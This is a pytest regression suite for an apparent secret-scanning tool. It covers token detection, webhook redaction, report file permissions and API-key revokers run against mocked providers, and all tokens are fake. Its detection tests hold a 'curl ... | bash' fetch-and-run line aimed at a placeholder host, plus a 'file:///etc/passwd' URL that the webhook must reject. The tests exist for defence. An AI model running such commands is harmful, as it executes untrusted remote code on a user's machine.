"""Regression tests for issues found in the code review.

Each test failed before its fix. Tokens are fake.
"""
from __future__ import annotations

import json
import os
import stat
import sys
from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest
import requests

from ghostcred.config import GhostCredConfig
from ghostcred.integrations import send_webhook_report
from ghostcred.lineage import build_lineage
from ghostcred.reporting import ReportService
from ghostcred.revocation.anthropic_revoker import AnthropicRevoker
from ghostcred.revocation.github_revoker import GitHubRevoker
from ghostcred.revocation.openai_revoker import OpenAIRevoker
from ghostcred.scanners import scan_codebase
from ghostcred.scanners.base import scan_text

TOKEN = "ghp_" + "A" * 36


# ── scanner: SKIP_DIRS must apply below the scan root only ──────────────────

def test_scan_root_inside_a_dir_named_build_is_still_scanned(tmp_path: Path):
    root = tmp_path / "build" / "proj"
    root.mkdir(parents=True)
    (root / ".env").write_text(f"GITHUB_TOKEN={TOKEN}\n")
    assert len(scan_codebase(root, salt="s")) == 1


def test_skip_dirs_inside_the_root_are_still_skipped(tmp_path: Path):
    (tmp_path / "node_modules").mkdir()
    (tmp_path / "node_modules" / "x.env").write_text(f"GITHUB_TOKEN={TOKEN}\n")
    (tmp_path / ".env").write_text("NOTHING=here\n")
    assert scan_codebase(tmp_path, salt="s") == []


# ── patterns: openai key needs a left boundary ──────────────────────────────

@pytest.mark.parametrize(
    "text",
    ["see risk-assessment-framework-document for details", "disk-encryption-service-configuration"],
)
def test_openai_pattern_ignores_hyphenated_words_ending_in_sk(text: str):
    assert [f.provider for f in scan_text(text, "a.md", "code", "s")] == []


@pytest.mark.parametrize(
    "prefix", ["", "OPENAI_API_KEY=", 'key = "', "Bearer ", "token: "]
)
def test_openai_pattern_still_matches_real_looking_keys(prefix: str):
    key = "sk-proj-" + "a1B2" * 8
    providers = [f.provider for f in scan_text(f"{prefix}{key}", "a.env", "env", "s")]
    assert "openai_api_key" in providers


# ── webhook: raw secrets must not leave via lineage; only http(s) URLs ──────

def _capture_urlopen():
    captured: dict = {}

    def fake(req, timeout=None):
        captured["body"] = req.data.decode()
        resp = MagicMock()
        resp.status = 200
        resp.__enter__ = lambda s: s
        resp.__exit__ = lambda *a: False
        return resp

    return captured, fake


def test_webhook_redacts_raw_secret_inside_lineage(tmp_path: Path):
    findings = scan_text(f"GITHUB_TOKEN={TOKEN}\n", "x.env", "env", "s")
    lineage = build_lineage(findings[0], tmp_path)
    svc = ReportService(webhook_url="https://example.invalid/hook")
    svc.build("r", findings, lineage_map={findings[0].fingerprint: lineage.to_public_dict()})
    captured, fake = _capture_urlopen()
    with patch("urllib.request.urlopen", fake):
        assert svc.deliver() is True
    assert TOKEN not in captured["body"]


def test_webhook_does_not_mutate_the_original_report():
    report = {"findings": [{"raw_secret": "s", "lineage": {"origin": {"raw_secret": "s"}}}]}
    _, fake = _capture_urlopen()
    with patch("urllib.request.urlopen", fake):
        send_webhook_report(report, "https://example.invalid/hook")
    assert report["findings"][0]["lineage"]["origin"]["raw_secret"] == "s"


@pytest.mark.parametrize("url", ["file:///etc/passwd", "ftp://example.com/x", "gopher://x"])
def test_webhook_rejects_non_http_schemes(url: str):
    with patch("urllib.request.urlopen") as urlopen:
        assert send_webhook_report({"findings": []}, url) is False
    urlopen.assert_not_called()


# ── report file permissions ─────────────────────────────────────────────────

@pytest.mark.skipif(sys.platform == "win32", reason="POSIX permissions")
def test_report_file_is_owner_only(tmp_path: Path):
    findings = scan_text(f"GITHUB_TOKEN={TOKEN}\n", "x.env", "env", "s")
    out = tmp_path / "report.json"
    svc = ReportService(report_path=out)
    svc.build("r", findings)
    svc.write()
    assert stat.S_IMODE(out.stat().st_mode) == 0o600


# ── revokers: never delete a key that was not uniquely identified ───────────

LEAKED = "sk-ant-api03-" + "L" * 90
OTHER = "sk-ant-api03-" + "O" * 90


from ghostcred.revocation.base import match_key_id  # noqa: E402


def test_match_key_id_picks_the_exact_key_not_the_first_with_the_same_prefix():
    keys = [{"id": "key_OTHER", "value": OTHER}, {"id": "key_LEAKED", "value": LEAKED}]
    assert match_key_id(keys, LEAKED) == "key_LEAKED"


def test_match_key_id_masked_values_match_on_visible_head_and_tail():
    def mask(s: str) -> str:
        return s[:16] + "*" * 20 + s[-4:]

    keys = [{"id": "key_OTHER", "redacted_value": mask(OTHER)}, {"id": "key_LEAKED", "redacted_value": mask(LEAKED)}]
    assert match_key_id(keys, LEAKED) == "key_LEAKED"


def test_match_key_id_refuses_ambiguous_and_missing():
    truncated = LEAKED[:10] + "*" * 20  # only the shared prefix is visible
    assert match_key_id([{"id": "a", "value": truncated}, {"id": "b", "value": truncated}], LEAKED) is None
    assert match_key_id([{"id": "k", "value": OTHER}], LEAKED) is None


# ── openai revoker: documented project-keys API (list projects, list keys, DELETE one) ──
def _openai_revoke(projects: dict[str, list[dict]], secret: str, page_size: int = 100):
    """projects: project_id -> keys. Fake API pages both lists with `after`/`has_more`/`last_id`."""
    deletes: list[str] = []

    def paged(items: list[dict], params: dict) -> dict:
        start = 0
        if params.get("after"):
            start = [i["id"] for i in items].index(params["after"]) + 1
        chunk = items[start : start + page_size]
        return {"data": chunk, "has_more": start + page_size < len(items), "last_id": chunk[-1]["id"] if chunk else None}

    def fake_get(url, **kw):
        r = MagicMock()
        r.status_code = 200
        params = kw.get("params") or {}
        if url.endswith("/organization/projects"):
            r.json.return_value = paged([{"id": pid} for pid in projects], params)
        else:
            pid = url.split("/organization/projects/")[1].split("/")[0]
            r.json.return_value = paged(projects[pid], params)
        return r

    def fake_delete(url, **kw):
        deletes.append(url)
        r = MagicMock()
        r.status_code = 200
        return r

    mod = "ghostcred.revocation.openai_revoker"
    with patch.dict(os.environ, {"GHOSTCRED_OPENAI_ADMIN_KEY": "admin"}), patch(
        f"{mod}.requests.get", fake_get
    ), patch(f"{mod}.requests.delete", fake_delete):
        result = OpenAIRevoker().revoke(secret, "fp", dry_run=False)
    return result, deletes


def _redacted(secret: str) -> str:
    return secret[:8] + "*" * 20 + secret[-4:]  # shape of redacted_value


def test_openai_deletes_the_matching_project_key_across_projects_and_pages():
    projects = {
        "proj_A": [{"id": "key_OTHER", "redacted_value": _redacted(OTHER)}],
        "proj_B": [{"id": "key_X", "redacted_value": _redacted(OTHER)}, {"id": "key_LEAKED", "redacted_value": _redacted(LEAKED)}],
    }
    result, deletes = _openai_revoke(projects, LEAKED, page_size=1)  # forces paging
    assert result.success is True
    assert len(deletes) == 1 and deletes[0].endswith("/organization/projects/proj_B/api_keys/key_LEAKED")


def test_openai_ambiguous_match_across_projects_deletes_nothing():
    key = lambda i: {"id": i, "redacted_value": _redacted(LEAKED)}  # noqa: E731
    result, deletes = _openai_revoke({"proj_A": [key("k1")], "proj_B": [key("k2")]}, LEAKED)
    assert result.success is False and deletes == []


# ── github revoker: real API by default, overridable for the mock ───────────

def _github_check_url(monkeypatch, env: str | None) -> str:
    if env is None:
        monkeypatch.delenv("GHOSTCRED_GITHUB_API_ROOT", raising=False)
    else:
        monkeypatch.setenv("GHOSTCRED_GITHUB_API_ROOT", env)
    urls: list[str] = []

    def fake_get(url, **kw):
        urls.append(url)
        raise requests.RequestException("stop")

    with patch("ghostcred.revocation.github_revoker.requests.get", fake_get):
        GitHubRevoker().check_live(TOKEN)
    return urls[0]


def test_github_liveness_check_targets_api_github_com_by_default(monkeypatch):
    assert _github_check_url(monkeypatch, None) == "https://api.github.com/user"


def test_github_api_root_can_be_overridden(monkeypatch):
    assert _github_check_url(monkeypatch, "http://localhost:5001/") == "http://localhost:5001/user"


# ── config: bad files fail clearly, scalars become lists ────────────────────

@pytest.mark.parametrize("body", ["min_confidence: [\n", "- a\n- b\n"])
def test_invalid_config_raises_a_clear_value_error(tmp_path: Path, body: str):
    (tmp_path / ".ghostcred.yml").write_text(body)
    with pytest.raises(ValueError, match=r"\.ghostcred\.yml"):
        GhostCredConfig.load(tmp_path)


def test_string_list_fields_are_wrapped_in_a_list(tmp_path: Path):
    (tmp_path / ".ghostcred.yml").write_text("ignore_paths: docs/*\ndocker_image_tags: app:1\n")
    cfg = GhostCredConfig.load(tmp_path)
    assert cfg.ignore_paths == ["docs/*"]
    assert cfg.docker_image_tags == ["app:1"]


def test_empty_config_file_still_loads_defaults(tmp_path: Path):
    (tmp_path / ".ghostcred.yml").write_text("")
    assert GhostCredConfig.load(tmp_path).min_confidence == 0.6


# ── second-pass review findings ─────────────────────────────────────────────

def test_webhook_malformed_url_returns_false_instead_of_raising():
    with patch("urllib.request.urlopen") as urlopen:
        assert send_webhook_report({"findings": []}, "http://[::1") is False
    urlopen.assert_not_called()


def test_webhook_label_shows_host_only():
    from ghostcred.integrations import webhook_label

    assert webhook_label("https://hooks.example.com/services/T0/B0/SECRETTOKEN?k=v") == "hooks.example.com"
    assert webhook_label("http://[::1") == "<invalid URL>"


def test_match_key_id_ignores_malformed_entries():
    from ghostcred.revocation.base import match_key_id

    keys = [None, "x", {"id": "k1", "value": 12345}, {"id": 5, "value": LEAKED}, {"id": "ok", "value": LEAKED}]
    assert match_key_id(keys, LEAKED) == "ok"


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX permissions")
def test_report_is_never_created_group_or_world_readable(tmp_path: Path, monkeypatch):
    # Without relying on a later chmod: the file must be born 0600 even under a lax umask.
    monkeypatch.setattr(os, "chmod", lambda *a, **k: None)
    old = os.umask(0o022)
    try:
        findings = scan_text(f"GITHUB_TOKEN={TOKEN}\n", "x.env", "env", "s")
        out = tmp_path / "fresh.json"
        svc = ReportService(report_path=out)
        svc.build("r", findings)
        svc.write()
    finally:
        os.umask(old)
    assert stat.S_IMODE(out.stat().st_mode) == 0o600


@pytest.mark.skipif(sys.platform == "win32", reason="POSIX permissions")
def test_existing_loose_report_is_tightened(tmp_path: Path):
    out = tmp_path / "old.json"
    out.write_text("{}")
    out.chmod(0o644)
    findings = scan_text(f"GITHUB_TOKEN={TOKEN}\n", "x.env", "env", "s")
    svc = ReportService(report_path=out)
    svc.build("r", findings)
    svc.write()
    assert stat.S_IMODE(out.stat().st_mode) == 0o600


# ── scanner hunt findings ───────────────────────────────────────────────────
import time

from ghostcred import plugin_manager
from ghostcred.scanners import scan_ai_toolchain
from ghostcred.scanners.base import redact

AWS_SECRET = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"  # AWS's documented example value


def test_aws_secret_is_found_in_env_style_assignment():
    providers = [f.provider for f in scan_text(f"AWS_SECRET_ACCESS_KEY={AWS_SECRET}\n", "a.env", "env", "s")]
    assert "aws_secret_key" in providers


def _quiet_ai_scan(root: Path, **kw):
    with patch("ghostcred.scanners.ai_toolchain_scanner._shell_history_files", return_value=kw.pop("history", [])):
        return scan_ai_toolchain(root, "s", **kw)


def test_ai_toolchain_scan_skips_vendored_directories(tmp_path: Path):
    vendored = tmp_path / "node_modules" / "pkg"
    vendored.mkdir(parents=True)
    (vendored / "mcp.json").write_text(f'{{"token": "{TOKEN}"}}')
    assert _quiet_ai_scan(tmp_path, include_global_configs=False) == []


@pytest.mark.parametrize("text", ["curl " * 20_000, "eyJ" * 33_000])
def test_regexes_stay_linear_on_hostile_input(text: str):
    start = time.perf_counter()
    scan_text(text, "x.txt", "code", "s")
    assert time.perf_counter() - start < 0.5


def test_real_jwt_and_curl_pipe_bash_are_still_detected():
    jwt = "eyJhbGciOiJIUzI1NiJ9." + "a" * 20 + "." + "b" * 20
    found = {f.provider for f in scan_text(f"{jwt}\ncurl -fsSL https://x.example/i.sh | bash\n", "a.sh", "code", "s")}
    assert {"jwt_token", "malicious_mcp_config"} <= found


@pytest.mark.parametrize("name", ["server.pem", "deploy.key", ".env.prod", ".npmrc"])
def test_secret_bearing_filenames_are_scanned(tmp_path: Path, name: str):
    body = f"GITHUB_TOKEN={TOKEN}\n"
    (tmp_path / name).write_text(body)
    assert len(scan_codebase(tmp_path, salt="s")) == 1


def test_plugin_load_failure_is_not_latched(monkeypatch):
    monkeypatch.setattr(plugin_manager, "_plugins_loaded", False)

    def boom(*a, **k):
        raise RuntimeError("bad entry point")

    monkeypatch.setattr(plugin_manager.pm, "load_setuptools_entrypoints", boom)
    with pytest.raises(RuntimeError):
        plugin_manager.load_plugins()
    assert plugin_manager._plugins_loaded is False
    monkeypatch.undo()
    plugin_manager.load_plugins()  # a retry must work, not hit "already registered"
    assert plugin_manager._plugins_loaded is True


def test_redact_fully_masks_short_and_medium_secrets():
    assert redact("a" * 15) == "*" * 15
    assert redact("a" * 19) == "*" * 19


def test_unwritable_report_path_does_not_crash_after_scan(tmp_path: Path):
    from click.testing import CliRunner
    from ghostcred.cli import main

    (tmp_path / "a.env").write_text(f"GITHUB_TOKEN={TOKEN}\n")
    bad = tmp_path / "no-such-dir" / "r.json"
    res = CliRunner().invoke(main, ["scan", "--path", str(tmp_path), "--json-out", str(bad), "--no-ai-toolchain"])
    assert not isinstance(res.exception, OSError), res.output
    assert "GhostCred Scan Summary" in res.output  # summary still printed
    assert res.exit_code == 1  # but the failed write is not silent


def test_lineage_does_not_count_the_origin_file_as_its_own_propagation(tmp_path: Path):
    from ghostcred.lineage.tracker import build_lineage

    (tmp_path / "build.log").write_text(f"token={TOKEN}\n")
    finding = scan_codebase(tmp_path, salt="s")[0]
    result = build_lineage(finding, tmp_path)
    assert result.propagations == []
    assert result.blast_radius_score == 10


def test_plant_decoys_survives_non_object_mcp_json(tmp_path: Path):
    from ghostcred.decoys import DecoyGenerator

    (tmp_path / ".cursor").mkdir()
    cfg = tmp_path / ".cursor" / "mcp.json"
    cfg.write_text("[]")
    assert DecoyGenerator.plant_decoys(tmp_path) == {}
    assert cfg.read_text() == "[]"  # a file we can't understand is left untouched


# ── metrics ───────────────────────────────────────────────────────────────────
from prometheus_client import REGISTRY

from ghostcred.metrics import prometheus_exporter as px


def _val(name: str, **labels):
    return REGISTRY.get_sample_value(name, labels) or 0.0


def test_findings_total_counts_a_secret_once_across_repeated_scans():
    before = _val("ghostcred_findings_total", provider="p_once", source_kind="code")
    for _ in range(3):  # the same finding seen on three watch intervals
        px.begin_scan()
        px.record_finding("p_once", "code", fingerprint="fp-once")
    assert _val("ghostcred_findings_total", provider="p_once", source_kind="code") == before + 1
    assert _val("ghostcred_open_findings", provider="p_once", source_kind="code") == 1  # current state, not cumulative


def test_begin_scan_drops_blast_radius_of_resolved_findings():
    px.record_blast_radius("fp-gone-0000000", 50)
    assert _val("ghostcred_blast_radius_score", fingerprint_short="fp-gone-0000") == 50
    px.begin_scan()
    assert _val("ghostcred_blast_radius_score", fingerprint_short="fp-gone-0000") == 0


def test_scan_duration_also_stamps_last_scan_time():
    px.record_scan_duration(1.0)
    assert time.time() - _val("ghostcred_last_scan_timestamp_seconds") < 5


def test_scan_can_export_metrics_to_a_textfile(tmp_path: Path):
    from click.testing import CliRunner
    from ghostcred.cli import main

    (tmp_path / "a.env").write_text(f"GITHUB_TOKEN={TOKEN}\n")
    out = tmp_path / "ghostcred.prom"
    res = CliRunner().invoke(main, ["scan", "--path", str(tmp_path), "--no-ai-toolchain", "--no-lineage", "--metrics-file", str(out)])
    assert res.exception is None or isinstance(res.exception, SystemExit), res.output
    text = out.read_text()
    assert "ghostcred_open_findings" in text and "ghostcred_last_scan_timestamp_seconds" in text


def test_watch_reports_a_busy_metrics_port_cleanly(tmp_path: Path, monkeypatch):
    from click.testing import CliRunner
    from ghostcred import cli

    def busy(port):
        raise OSError(98, "Address already in use")

    monkeypatch.setattr(cli, "serve_metrics", busy)
    res = CliRunner().invoke(cli.main, ["watch", "--path", str(tmp_path)])
    assert res.exit_code == 1 and "9308" in res.output and not isinstance(res.exception, OSError)


# ── redacted reports ──────────────────────────────────────────────────────────
def test_redact_report_keeps_raw_secret_out_of_the_json_file(tmp_path: Path):
    from click.testing import CliRunner
    from ghostcred.cli import main

    (tmp_path / "a.env").write_text(f"GITHUB_TOKEN={TOKEN}\n")
    out = tmp_path / "r.json"
    res = CliRunner().invoke(main, ["scan", "--path", str(tmp_path), "--no-ai-toolchain", "--lineage",
                                    "--json-out", str(out), "--redact-report"])
    assert res.exception is None or isinstance(res.exception, SystemExit), res.output
    text = out.read_text()
    assert TOKEN not in text  # not in findings, not in lineage
    assert json.loads(text)["findings"][0]["redacted"]


def test_unredacted_report_warns_that_it_holds_raw_secrets(tmp_path: Path):
    from click.testing import CliRunner
    from ghostcred.cli import main

    (tmp_path / "a.env").write_text(f"GITHUB_TOKEN={TOKEN}\n")
    res = CliRunner().invoke(main, ["scan", "--path", str(tmp_path), "--no-ai-toolchain",
                                    "--json-out", str(tmp_path / "r.json")])
    assert "raw secrets" in res.output


# ── anthropic revoker: documented Admin API (list + status=inactive, never DELETE) ──
def _hint(secret: str) -> str:
    return secret[:16] + "..." + secret[-4:]  # shape of the API's partial_key_hint


def _anthropic_revoke(pages: list[dict], secret: str):
    gets, posts, deletes = [], [], []

    def fake_get(url, **kw):
        gets.append((url, kw.get("params") or {}))
        r = MagicMock()
        r.status_code = 200
        r.json.return_value = pages[len(gets) - 1]
        return r

    def fake_post(url, **kw):
        posts.append((url, kw.get("json")))
        r = MagicMock()
        r.status_code = 200
        return r

    def fake_delete(url, **kw):
        deletes.append(url)
        r = MagicMock()
        r.status_code = 204
        return r

    mod = "ghostcred.revocation.anthropic_revoker"
    with patch.dict(os.environ, {"GHOSTCRED_ANTHROPIC_ADMIN_KEY": "admin"}), patch(
        f"{mod}.requests.get", fake_get
    ), patch(f"{mod}.requests.post", fake_post), patch(f"{mod}.requests.delete", fake_delete):
        result = AnthropicRevoker().revoke(secret, "fp", dry_run=False)
    return result, gets, posts, deletes


def test_anthropic_deactivates_matching_key_across_pages_without_delete():
    pages = [
        {"data": [{"id": "apikey_OTHER", "partial_key_hint": _hint(OTHER)}], "has_more": True, "last_id": "apikey_OTHER"},
        {"data": [{"id": "apikey_LEAKED", "partial_key_hint": _hint(LEAKED)}], "has_more": False},
    ]
    result, gets, posts, deletes = _anthropic_revoke(pages, LEAKED)
    assert result.success is True
    assert gets[0][0].endswith("/organizations/api_keys") and gets[1][1].get("after_id") == "apikey_OTHER"
    assert len(posts) == 1 and posts[0][0].endswith("/organizations/api_keys/apikey_LEAKED")
    assert posts[0][1] == {"status": "inactive"}
    assert deletes == []


def test_anthropic_ambiguous_or_missing_hint_changes_nothing():
    same = [{"id": "a", "partial_key_hint": _hint(LEAKED)}, {"id": "b", "partial_key_hint": _hint(LEAKED)}]
    for data in (same, [{"id": "c", "partial_key_hint": _hint(OTHER)}], [{"id": "d", "partial_key_hint": None}]):
        result, _, posts, deletes = _anthropic_revoke([{"data": data, "has_more": False}], LEAKED)
        assert result.success is False and posts == [] and deletes == []


# ── github revoker: documented no-auth /credentials/revoke for user tokens ──
def _github_revoke(secret: str, status: int = 202):
    from ghostcred.revocation.github_revoker import GitHubRevoker

    calls: dict[str, list] = {"post": [], "delete": []}

    def fake(kind):
        def _call(url, **kw):
            calls[kind].append((url, kw))
            r = MagicMock()
            r.status_code = status
            return r
        return _call

    mod = "ghostcred.revocation.github_revoker"
    with patch(f"{mod}.requests.post", fake("post")), patch(f"{mod}.requests.delete", fake("delete")):
        result = GitHubRevoker().revoke(secret, "fp", dry_run=False)
    return result, calls


def test_github_pat_is_revoked_via_unauthenticated_credentials_endpoint():
    result, calls = _github_revoke(TOKEN)
    url, kw = calls["post"][0]
    assert result.success is True and calls["delete"] == []
    assert url.endswith("/credentials/revoke")
    assert kw["json"] == {"credentials": [TOKEN]}
    # GitHub answers 403 to authenticated calls, so the token must not be sent as a header.
    assert not any(k.lower() == "authorization" for k in kw.get("headers", {}))


def test_github_credentials_endpoint_refusal_is_reported_as_failure():
    result, _ = _github_revoke(TOKEN, status=422)
    assert result.success is False and "422" in result.detail


def test_github_installation_token_still_uses_its_own_delete_endpoint():
    ghs = "ghs_" + "B" * 36
    result, calls = _github_revoke(ghs, status=204)
    assert result.success is True and calls["post"] == []
    assert calls["delete"][0][0].endswith("/installation/token")
